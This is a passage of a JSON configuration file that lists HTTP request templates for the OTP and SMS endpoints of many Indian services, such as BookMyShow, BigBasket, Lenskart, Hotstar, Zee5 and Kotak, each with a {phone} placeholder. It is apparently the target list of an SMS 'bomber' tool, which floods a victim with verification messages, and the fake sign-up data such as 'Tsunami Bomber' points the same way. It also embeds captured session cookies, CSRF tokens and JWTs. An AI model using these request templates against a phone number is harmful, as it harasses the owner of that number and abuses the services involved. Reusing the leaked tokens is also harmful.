        "cookie": "__zlcmid=10IjS9ldmuaIwof; _co_session_active=1; _gac_UA-132222061-1=1.1600720006.EAIaIQobChMIvouozor76wIVMcEWBR1y6QeAEAAYASAAEgKbQPD_BwE; _gid=GA1.3.1265004790.1600719997; _ga=GA1.3.1759859626.1600719997; _fbp=fb.2.1600720004859.138019050; _hjIncludedInSessionSample=1; _gac_UA-132222061-1=1.1600720006.EAIaIQobChMIvouozor76wIVMcEWBR1y6QeAEAAYASAAEgKbQPD_BwE; _gid=GA1.4.1265004790.1600719997; _ga=GA1.4.1759859626.1600719997; AWSALB=dc39iVQJB7z5bxbK+8AZ/kOwW29goA5mAejiW5ecDoRFe5kGjNfw2I7KdE72gvy0JdR+T98HU7sz/9SX2sS7zbjR5mfmkhdngzxHGshtH9XM94QFW5L0uL+aIzpf; cto_bundle=wRx-il9KZ1ZVUFBBUEdtaDhUbExxZnBYcTJTOXZXd050Z0E3TnElMkZqNyUyRlZ3VGRZcGNuZjJJUDZ4MFlyZk9waTdsQjJLMUFtWDlpdG1XWG5iT1hZSU9VeGslMkJRQ21uJTJCaWplbW94cEZaaDZpZ3FMMnBKUmV3OFN4d1h6SVo3clQ1VjFQOEtQS2RLV2U0ajBPMnc1NnJyMUwlMkYxSkVnJTNEJTNE; _uetvid=d753b1ed7dd67a59bebc401d8ab4515b; _uetsid=946c3602e20e8980818f215fc8fac48f; _gcl_au=1.1.2026770221.1600758975; wh-widget-cookie=1; _hjid=30609baa-1084-4a2e-998c-54e41f4084fd; _hjTLDTest=1"
      },
      "data": {
        "_raw": "&mobileval={phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "BookMyShow_1",
      "method": "POST",
      "url": "https://in.bookmyshow.com/pwa/api/uapi/otp/send",
      "headers": {
        "Host": "in.bookmyshow.com",
        "content-length": "108",
        "accept": "application/json",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "content-type": "application/json",
        "origin": "https://in.bookmyshow.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://in.bookmyshow.com/login/otp?referer=/my-profile&phoneNumber=9519874704&email=&source=web",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "G_ENABLED_IDPS=google; __gads=ID=d26aff9d3d5b5940:T=1600760478:S=ALNI_MYNMzi7KJxqglyRDRdb3Nr2POPTCQ; WZRK_S_RK4-47R-98KZ=%7B%22p%22%3A2%2C%22s%22%3A1600760468%2C%22t%22%3A1600760475%7D; __cfruid=8e5d4c1f350ee79cb716173f1ffdbf6d93c83193-1600760464; WZRK_G=0cf00ce388574ff6ba9d04426bc06a73; _fbp=fb.1.1600760469186.748107165; _gat_UA-27207583-8=1; tvc_bmscookie_gid=GA1.2.385961487.1600760469; tvc_bmscookie=GA1.2.791995216.1600760469; AMP_TOKEN=%24NOT_FOUND; rgn=%7B%22regionCode%22%3A%22FAZA%22%2C%22regionName%22%3A%22Faizabad%22%2C%22subCode%22%3A%22%22%2C%22subName%22%3A%22%22%2C%22regionNameSlug%22%3A%22faizabad%22%2C%22regionCodeSlug%22%3A%22faza%22%2C%22Lat%22%3A%2226.7732%22%2C%22Long%22%3A%2282.1442%22%7D; overrideArea=%22true%22; userNotified=false; sessionId=1600760454038; _gcl_au=1.1.1886680337.1600760453; preferences=%7B%22ticketType%22%3A%22M-TICKET%22%7D; bmsId=1.970754064.1600760445681; __cfduid=d81aa31782d9363b10830a4a64d9b9ad71600760445"
      },
      "data": {
        "channel": "phone",
        "subChannel": "sms",
        "details": {
          "phone": "{phone}",
          "origin": "https://in.bookmyshow.com"
        }
      },
      "phone_format": "raw"
    },
    {
      "name": "BigBasket",
      "method": "POST",
      "url": "https://www.bigbasket.com/mapi/v4.0.0/member-svc/otp/send/",
      "headers": {
        "Host": "www.bigbasket.com",
        "content-length": "27",
        "accept": "application/json",
        "x-csrftoken": "gHbsx6okji95qhYgKApxE9vPjHhYlpBkgVd73fh23WRxl9XfmikiznVB1Jy2X2ED",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "x-channel": "BB-PWA",
        "content-type": "application/json",
        "origin": "https://www.bigbasket.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.bigbasket.com/auth/login/",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "adb=0; G_ENABLED_IDPS=google; bigbasket.com=9431754c-9582-4b9f-b24b-532a320f74f7; ts=\"2020-09-22 13:20:05.803\"; _fbp=fb.1.1600761006368.1940593604; _gcl_au=1.1.1149181141.1600761003; bb_home_cache=a85e99f3.431.visitor; _bb_rd=1; _bb_rdt=\"MzEzOTUwNDU2Ng==.1\"; _bb_aid=\"MzE5NTMyMDU0Nw==\"; _bb_tc=1; sessionid=bjd52bw7pig7mpw92e621b4nmbjllpdg; _bb_hid=454; _client_version=2321; data=%7B%22referrerInPageContext%22%3A%22backbtn%22%7D; _gat_gtag_UA_27455376_1=1; _gid=GA1.2.467547806.1600760997; _ga=GA1.2.1059142911.1600760997; bb_home_cache=a85e99f3.431.visitor; csrftoken=gHbsx6okji95qhYgKApxE9vPjHhYlpBkgVd73fh23WRxl9XfmikiznVB1Jy2X2ED; _bb_cid=27; _bb_dsid=; _bb_vid=MzgxMTEyNTc0OA==; _bb_nhid=454; _bb_loid=j:null; PWA=1; _bb_locSrc=akamai"
      },
      "data": {
        "identifier": "{phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "FloMattress",
      "method": "POST",
      "url": "https://cod.flomattress.com/api/otp",
      "headers": {
        "Host": "cod.flomattress.com",
        "Connection": "keep-alive",
        "Content-Length": "49",
        "Accept": "application/json, text/javascript, */*; q=0.01",
        "Save-Data": "on",
        "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "Origin": "https://www.flomattress.com",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.flomattress.com/account/register",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "_raw": "number={phone}&store=hushbedding.myshopify.com"
      },
      "phone_format": "raw"
    },
    {
      "name": "Banggood",
      "method": "POST",
      "url": "https://m.banggood.in/index.php?com=login&t=sendMtSms&c=api",
      "headers": {
        "Host": "m.banggood.in",
        "content-length": "65",
        "accept": "application/json",
        "x-requested-with": "XMLHttpRequest",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://m.banggood.in",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://m.banggood.in/login.html",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "akaas_WWW1ABTestS=1600784215~rv=86~id=142dea7c39dcdf1aa52b02a9edb65857; _sctr=1|1600713000000; cto_bundle=B7YX1V9xWSUyRldtWUJzY1VIWGlhOHphUDlBTiUyQjZFcUNVeG0zQkx5d3RRQ3owTjl6SWJPOXhrcDlEWnZYRU56VXV4RG4wS0M3TG51amtLclhqMzUxclpzR3lPVjdIQnVJWkJBJTJCRSUyQm9XQ1JZRUp1cWZkWGhOaHV1UmMya2RKcnZGSGFQQ3NDWFB6Y0YlMkZONExtJTJCeFUwS3NneU95TnclM0QlM0Q; _pin_unauth=dWlkPVl6WXpNakF6TVRRdE0yUXpaaTAwTVRCa0xUZ3pNVE10TmpZNU5qTmhOMkZsTldZNSZycD1abUZzYzJV; _fbp=fb.1.1600762304817.979546076; _scid=930e7858-2b7d-47c6-a7b0-4306a8a4efa7; _gat_gtag_UA_130998589_1=1; _gat=1; _uetvid=4faf4aa86abe62cd3ce3e8cb0e169210; _uetsid=df92279395a7aff562f9f533491d5452; rec_sid=3795718099|1600762296; __bgvisit=1600762296137|admitad|aff|c91a7584326ca1bb44e73ab144f4861e|866755|0|2|null; _bg_w_c=b7a49103f1e175e2914b67e6ddb19ad5; installBGAPP=1; _gid=GA1.2.1887335251.1600762290; _ga=GA1.2.2008480368.1600762290; SearchWare=WyJ1c2EiLCJ1ayIsImhrIiwiYXUiLCJmciIsImd3dHIiLCJlcyIsInJ1IiwiY3oiLCJhZSJd; new_user=1; _gcl_au=1.1.1822847057.1600762288; __bgresource=affiliate; rec_uid=1578453606|1600762285; __bguser=1600762284904|1560641939780|1560641939780|1600762284904; __bgqueue=1600762284904|admitad|aff|c91a7584326ca1bb44e73ab144f4861e|866755|0|2|0|; __bgcookie=0|; countryCookie=%7B%22code%22%3Anull%2C%22name%22%3Anull%2C%22currency%22%3A%22INR%22%2C%22zone_id%22%3A%22%22%2C%22zone_code%22%3A%22%22%2C%22zone_name%22%3A%22%22%7D; currency=INR; _bgLang=en-GB; WebApp_SID=7f9e857355eff99028eb4e66c2d4e9d2"
      },
      "data": {
        "_raw": "mobilePhone={phone}&countryPhoneCode=91&type=1&verifyCode=KmUu"
      },
      "phone_format": "raw"
    },
    {
      "name": "Lenskart_1",
      "method": "POST",
      "url": "https://api.lenskart.com/v2/customers/sendOtp",
      "headers": {
        "Host": "api.lenskart.com",
        "content-length": "26",
        "origin": "https://www.lenskart.com",
        "x-b3-traceid": "991600776345288",
        "user-agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "content-type": "application/json;charset=UTF-8",
        "accept": "application/json, text/plain, */*",
        "cache-control": "no-cache, no-store",
        "x-session-token": "3bcac6f3-bda5-4370-8dc1-eebd8274b399",
        "x-api-client": "mobilesite",
        "referer": "https://www.lenskart.com/customer/account/login",
        "accept-encoding": "gzip, deflate",
        "accept-language": "en-US"
      },
      "data": {
        "telephone": "{phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "UrbanClap",
      "method": "POST",
      "url": "https://www.urbanclap.com/api/v2/growth/profile/generateOTP",
      "headers": {
        "Host": "www.urbanclap.com",
        "content-length": "100",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "content-type": "application/json;charset=UTF-8",
        "accept": "application/json, text/plain, */*",
        "cache-control": "no-cache",
        "x-device-os": "web",
        "x-version-name": "web_v4.137.2",
        "save-data": "on",
        "x-client-key": "f4113c23a68c9cb3bf695c4490f9f3da9abc8674712f5b870906ec26bab7602aed85ad71640e8d9f785ea09db5a298a950b335adc5b8cbb6ce58209e2912eac6",
        "x-device-id": "ucuf1348-a14e179422-8c71-b87f-9eb1-edeca1376e-1600777338230",
        "x-version-code": "4.137.2",
        "origin": "https://www.urbancompany.com",
        "sec-fetch-site": "cross-site",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "country_id": "IND",
        "phone": {
          "isd_code": "+91",
          "phone_wo_isd": "{phone}"
        },
        "device_type": "customer"
      },
      "phone_format": "raw"
    },
    {
      "name": "Ajio_3",
      "method": "POST",
      "url": "https://login.web.ajio.com/api/auth/signupSendOTP",
      "headers": {
        "Host": "login.web.ajio.com",
        "Connection": "keep-alive",
        "Content-Length": "159",
        "accept": "application/json",
        "Origin": "https://www.ajio.com",
        "User-Agent": "Mozilla/5.0 (Linux; Android 5.1.1; SM-J320F Build/LMY47V) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/55.0.2883.91 Mobile Safari/537.36",
        "content-type": "application/json",
        "Referer": "https://www.ajio.com/signup",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-GB,en-US;q=0.8,en;q=0.6"
      },
      "data": {
        "firstName": "Djdhdjsjsjsjsk",
        "login": "xjdjdosh@gmail.com",
        "password": "spider##1213",
        "genderType": "Female",
        "mobileNumber": "{phone}",
        "requestType": "SENDOTP"
      },
      "phone_format": "raw"
    },
    {
      "name": "Lenskart_2",
      "method": "POST",
      "url": "https://api.lenskart.com/v2/customers/sendOtp",
      "headers": {
        "Host": "api.lenskart.com",
        "content-length": "26",
        "origin": "https://www.lenskart.com",
        "x-b3-traceid": "991603826710278",
        "user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; SM-J320F Build/LMY47V) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/55.0.2883.91 Mobile Safari/537.36",
        "content-type": "application/json;charset=UTF-8",
        "accept": "application/json, text/plain, */*",
        "cache-control": "no-cache, no-store",
        "x-session-token": "59dc2d84-55e6-4fc7-be6d-958b458ccd1e",
        "x-api-client": "mobilesite",
        "referer": "https://www.lenskart.com/customer/account/login",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-GB,en-US;q=0.8,en;q=0.6"
      },
      "data": {
        "telephone": "{phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "SonyLIV_2",
      "method": "POST",
      "url": "https://apiv2.sonyliv.com/AGL/1.6/A/ENG/WEB/IN/CREATEOTP",
      "headers": {
        "Host": "apiv2.sonyliv.com",
        "content-length": "111",
        "device_id": "5836d9e1f6cb4f029bb44161b37c4fa0-1600956156120",
        "security_token": "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJpYXQiOjE2MDM4Mjc0NTEsImV4cCI6MTYwNTEyMzQ1MSwiYXVkIjoiKi5zb255bGl2LmNvbSIsImlzcyI6IlNvbnlMSVYiLCJzdWIiOiJzb21lQHNldGluZGlhLmNvbSJ9.Pxfpv3puWt_4sbltsDa2UsmgeeSp30KK2lePV15-_AQ1dQ4Q6Iq6W2fKEpXUaz4WnXEMxIHTu4u7RRYjkp4SgKzuRFD4rMYyWxPBqdz2Xdsqp3eCYjza_re4bbJigWoF0X-X9Tue5D1wBjxr_XWlk9apED8gmzewR3SQnHgnFSf-TRqvb8v9nLofBcCLTLKs11yHDmZv8WN9Hi4G_xXxoRN1IqjqW4kHbXvw8hHxzyQZPAgmP18FZkJk62vHTUOcIa1cAFXrRl9yInqUj3UDaPVIJ4tu7XQGuTjn21iqusgWkXKtKnoeHftWrxbd645JeeBQik1b8qESSYCI1xMzD01eEcmaxaSP5abuCEMBGHmGIVwpyskiSwkBT-cuZe216i07XxZuaeo29mXrkuizNXfhAgZ1GvLD22rYOHt-PaGA-bKy_wHZv6ILf6Wt9XwuuxzroRKd_IS2Nl3pNMRzTl1UJ02uCTWw8RIdLFykiH3lBXSv4OkHMVUVJJp6KSSQHuH8Ejw3Zjag_rL2XkZvU7T9dT1ddforRk92_nuE96NTaj_UM-gb920oYoGBIxD-CoR5EvqbWlN4WzFF-AaV4auYobW9y1c0i-LiZrPE7dkDyuWSBsk1R-fBpTQDV2OhmbvWYiquurrKFhY5HFZy6bZ-Xrw_58mkn7-Ek0LaAEQ",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/json",
        "accept": "application/json, text/plain, */*",
        "session_id": "1b3e01a7268d4aff933446f020e2f3ab-1603827494316",
        "x-via-device": "true",
        "app_version": "3.1.42.3",
        "origin": "https://www.sonyliv.com",
        "sec-fetch-site": "same-site",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "mobileNumber": "{phone}",
        "channelPartnerID": "MSMIND",
        "country": "IN",
        "timestamp": "2020-10-27T19:39:13.355Z"
      },
      "phone_format": "raw"
    },
    {
      "name": "Voot_2",
      "method": "POST",
      "url": "https://us-central1-vootdev.cloudfunctions.net/usersV3/v3/checkUser",
      "headers": {
        "Host": "us-central1-vootdev.cloudfunctions.net",
        "content-length": "59",
        "accept": "application/json, text/plain, */*",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/json;charset=UTF-8",
        "origin": "https://www.voot.com",
        "sec-fetch-site": "cross-site",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.voot.com/",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "type": "mobile",
        "mobile": "{phone}",
        "countryCode": "+91"
      },
      "phone_format": "with_plus91"
    },
    {
      "name": "Zee5",
      "method": "GET",
      "url": "https://b2bapi.zee5.com/device/sendotp_v1.php?phoneno={phone}",
      "headers": {
        "Host": "b2bapi.zee5.com",
        "Connection": "keep-alive",
        "Accept": "*/*",
        "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "Origin": "https://www.zee5.com",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.zee5.com/",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "phone_format": "raw"
    },
    {
      "name": "AltBalaji_2",
      "method": "POST",
      "url": "https://api.cloud.altbalaji.com/accounts/mobile/verify?domain=IN",
      "headers": {
        "Host": "api.cloud.altbalaji.com",
        "Connection": "keep-alive",
        "Content-Length": "86",
        "Accept": "application/json, text/plain, */*",
        "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "X-API-KEY": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ik1TalA5OXV4OGhLazFrS1UifQ.eyJwaG9uZV9udW1iZXIiOiI5NTE5ODc0NzA0IiwiY291bnRyeV9jb2RlIjoiOTEiLCJwbGF0Zm9ybSI6IndlYiIsImV4cCI6MTYwMzkxNTgyNjcxMH0.xpvhIZb9W-sLsITPKBusMKguK_2WzIioXJSwAjtzCnU",
        "Content-Type": "application/json",
        "Origin": "https://www.altbalaji.com",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.altbalaji.com/",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "phone_number": "{phone}",
        "country_code": "91",
        "platform": "web",
        "exp": 1603915826710
      },
      "phone_format": "raw"
    },
    {
      "name": "Hotstar_2",
      "method": "PUT",
      "url": "https://api.hotstar.com/um/v3/users/037a0fe368304ec798c3a1480936a112/register?register-by=phone_otp",
      "headers": {
        "Host": "api.hotstar.com",
        "content-length": "51",
        "x-hs-usertoken": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJ1bV9hY2Nlc3MiLCJleHAiOjE2MDQ0MzQ5NDUsImlhdCI6MTYwMzgzMDE0NSwiaXNzIjoiVFMiLCJzdWIiOiJ7XCJoSWRcIjpcIjAzN2EwZmUzNjgzMDRlYzc5OGMzYTE0ODA5MzZhMTEyXCIsXCJwSWRcIjpcImQzZmU0ZDAyMzYxODRhNGFiYmE0M2Q0MDY2Y2RhYjBkXCIsXCJuYW1lXCI6XCJHdWVzdCBVc2VyXCIsXCJpcFwiOlwiNDcuOS4xMjIuNDVcIixcImNvdW50cnlDb2RlXCI6XCJpblwiLFwiY3VzdG9tZXJUeXBlXCI6XCJudVwiLFwidHlwZVwiOlwiZ3Vlc3RcIixcImlzRW1haWxWZXJpZmllZFwiOmZhbHNlLFwiaXNQaG9uZVZlcmlmaWVkXCI6ZmFsc2UsXCJkZXZpY2VJZFwiOlwiZmFhODhmMDUtNzQzMi00MTAzLTk4ODYtN2JkOTM0ZjVjM2ExXCIsXCJwcm9maWxlXCI6XCJBRFVMVFwiLFwidmVyc2lvblwiOlwidjJcIixcInN1YnNjcmlwdGlvbnNcIjp7XCJpblwiOnt9fSxcImlzc3VlZEF0XCI6MTYwMzgzMDE0NTg4NH0iLCJ2ZXJzaW9uIjoiMV8wIn0.ATU4GrG4KucvkynhrFdg28qJ9LRwsN5MoWHlirRQsqo",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/json",
        "x-hs-platform": "PCTV",
        "x-country-code": "IN",
        "x-hs-device-id": "faa88f05-7432-4103-9886-7bd934f5c3a1",
        "hotstarauth": "st=1603830144~exp=1603836144~acl=/um/v3/*~hmac=cc2a715c0f26045e44e271d198ae382468d8a7dcb08825623016d6dcea06072d",
        "x-hs-appversion": "6.93.0",
        "x-request-id": "faa88f05-7432-4103-9886-7bd934f5c3a1",
        "accept": "*/*",
        "origin": "https://www.hotstar.com",
        "sec-fetch-site": "same-site",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.hotstar.com/",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "phone_number": "{phone}",
        "country_prefix": "91"
      },
      "phone_format": "raw"
    },
    {
      "name": "Dream11_2",
      "method": "POST",
      "url": "https://www.dream11.com/graphql/mutation/pwa/register",
      "headers": {
        "Host": "www.dream11.com",
        "content-length": "316",
        "accept": "*/*",
        "device": "pwa",
        "x-csrf": "fb1f1947-4547-392d-9a28-a9de30d9e766",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/json",
        "origin": "https://www.dream11.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.dream11.com/register?testcode=affpwa2&utm_source=VcomIndWeb&utm_medium=cpr&utm_campaign=98885&utm_content=20200919",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "WZRK_S_W4R-49K-494Z=%7B%22p%22%3A1%2C%22s%22%3A1602759175%2C%22t%22%3A1602759175%7D; dh_user_id=91c4edf0-0ed4-11eb-9f02-755b4004c50d; WZRK_G=dc2112f4850746a0b8b47c233471fe4a; ajs_anonymous_id=%2218835b7c-2e60-48c2-a6c4-79dc7e7c169a%22; G_ENABLED_IDPS=google; __csrf=fb1f1947-4547-392d-9a28-a9de30d9e766"
      },
      "data": {
        "query": "mutation register( $email: String! $mobileNumber: String! $password: String! $site: String) { registerSendOTPMutation( email: $email mobileNumber: $mobileNumber password: $password site: $site ) { message }}",
        "variables": {
          "email": "tsunami@gmail.com",
          "mobileNumber": "{phone}",
          "password": "tsunami@123astronomia"
        }
      },
      "phone_format": "raw"
    },
    {
      "name": "Quikr",
      "method": "POST",
      "url": "https://www.quikr.com/core/sendOtp?_t=0e2ed2ef8cff0015a917b9cf98ccaea3",
      "headers": {
        "Host": "www.quikr.com",
        "content-length": "624",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
        "accept": "*/*",
        "origin": "https://www.quikr.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.quikr.com/SignIn?redirect=https%3A%2F%2Fwww.quikr.com%2F",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "__utmb=119021961.4.9.1603857402954; _jk_id=ff9d1bcb-918d-49f4-bb9b-bb5a8f6628f7.1603857388.1.1603857388.; _fbp=fb.1.1603857388273.785408433; _gcl_au=1.1.1726929010.1603857388; __utmt=1; __utmz=119021961.1603857384.1.1.utmcsr=(direct)|utmccn=(direct)|utmcmd=(none); __utmc=119021961; __utma=119021961.1718379111.1603857381.1603857384.1603857384.1; __redirectUrl=https%3A%2F%2Fwww.quikr.com%2F; _gat_quikrRUMTracker=1; _gat_quikrCrossCategoryRecommendationTracker=1; _gat_quikrPWATracker=1; utmztrack=utmcsr%3D%28direct%29%7Cutmccn%3D%28direct%29%7Cutmcmd%3D%28none%29; abRandMobile=23; _gid=GA1.2.355756152.1603857381; _ga=GA1.2.1718379111.1603857381; __at=eb75a6ee-1fbe-4f22-9b01-fc6fd80be4b0; brsampl=79253.79107; abRand=17; new_prefer_city=www; prefer_city_id=1"
      },
      "data": {
        "_raw": "user={phone}&CSRFKey=login_csrf_token&CSRFValue=2d798470b2fb7b96d59d41ce289f6b88&token=03AGdBq250swygN0BZpSQUIeR3kzgOs7dzUMwPxeC99DpmRiCqpfyUMLfFITJT6V6KAV8T94vfhY7IYg0Dg4DK5Vy8SEhGXg5XrKqRI1K6YqQwTOCWu9w6cwVSXhTXFXPraD6tYAumNW92Czo3wer9VOEmbYDZpvVVT3kgLzbFCPGu_BZjakj6dF1LkyajBiiWDqSiV15D73atPRfUdo_7CAjBrtzEyyKorYztttEWIhqMI-wKXL_EGtyDAhDRVnQKIjKvMzW4vVYSUWiQ5ffKM7KUlNvy8QJAIYD-3sJ-TT9mD5WP1KgPuw8dbyDvLFv36q7-IDMJYWU0nZXa6Ot8rVPqqqAkCZcoCcLcCHPFGj_pheOOkoEEo7E022NTJBPHxXUVA7fJP8zqXFWjajX0ljFT6iZj5qB5yEOviiTj1kTtt1xmfea7Zs7WtwV9QKd5ytbheE-VUAxoFcRff-6zXSSerEXVdwv892fnnhSVbYWH3pABRoyr2Wh1RVBpYREY8fYihyu9V358&v3=true"
      },
      "phone_format": "raw"
    },
    {
      "name": "Kotak_1",
      "method": "POST",
      "url": "https://www.kotak.com/811-savingsaccount-ZeroBalanceAccount/811/save-home-mobile.action?source=VKYCIL&banner=ILVKYClaunch&pubild=VKYClaunchmailer_1696_&SWNToken=1603857481489&flw=vkyc",
      "headers": {
        "Host": "www.kotak.com",
        "Connection": "keep-alive",
        "Content-Length": "143",
        "Accept": "application/json, text/javascript, */*; q=0.01",
        "X-Requested-With": "XMLHttpRequest",
        "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "Origin": "https://www.kotak.com",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.kotak.com/811-savingsaccount-ZeroBalanceAccount/811/vkyc-home.action?source=VKYCIL&banner=ILVKYClaunch&pubild=VKYClaunchmailer_1696_",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8",
        "Cookie": "JSESSIONID=0000P-ep34ciOrPvp1ymnR48y_E:-1; NSC_JO0ork0tdyr4qd4blzcfyrcuwai1eb0=ffffffff09023da045525d5f4f58455e445a4a42150c; _gcl_au=1.1.1243881610.1603857484; WZRK_G=7ce1a924d4324651b5060fb3eb9c1e87; WZRK_S_W4W-5K7-K75Z=%7B%22p%22%3A1%2C%22s%22%3A1603857484%2C%22t%22%3A1603857484%7D; _ga=GA1.2.494540412.1603857484; _gid=GA1.2.844884659.1603857484; _uetsid=c7f02f4018d111ebb67e1da217874a38; _uetvid=c7f28de018d111eb8cbb5dd28b9f9334; _fbp=fb.1.1603857484947.174573870; _dc_gtm_UA-4203568-53=1; _gat_UA-4203568-53=1; _gat_UA-4203568-59=1; _hjTLDTest=1; _hjid=a83b36d7-433b-41f6-8ede-161af7e27204; _hjAbsoluteSessionInProgress=0; _gaexp=GAX1.2.kNrNERU2Qx2igfIj9Nwmtw.18644.1; _gat_gtag_UA_4203568_53=1"
      },
      "data": {
        "_raw": "cust_full_name=Tsunami+Bomber&cust_email=tsunami%40gmail.com&cust_mobile={phone}&cust_political_disclaimer=Yes&cust_fatca_disclaimer=Yes"
      },
      "phone_format": "raw"
    },
    {
      "name": "Kotak_2",
      "method": "POST",
      "url": "https://www.kotak.com/811-savingsaccount-ZeroBalanceAccount/811/resend-otp0on-call.action?SWNToken=1603857646468&flw=vkyc",
      "headers": {
        "Host": "www.kotak.com",
        "Connection": "keep-alive",
        "Content-Length": "0",
        "Accept": "application/json, text/javascript, */*; q=0.01",
        "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
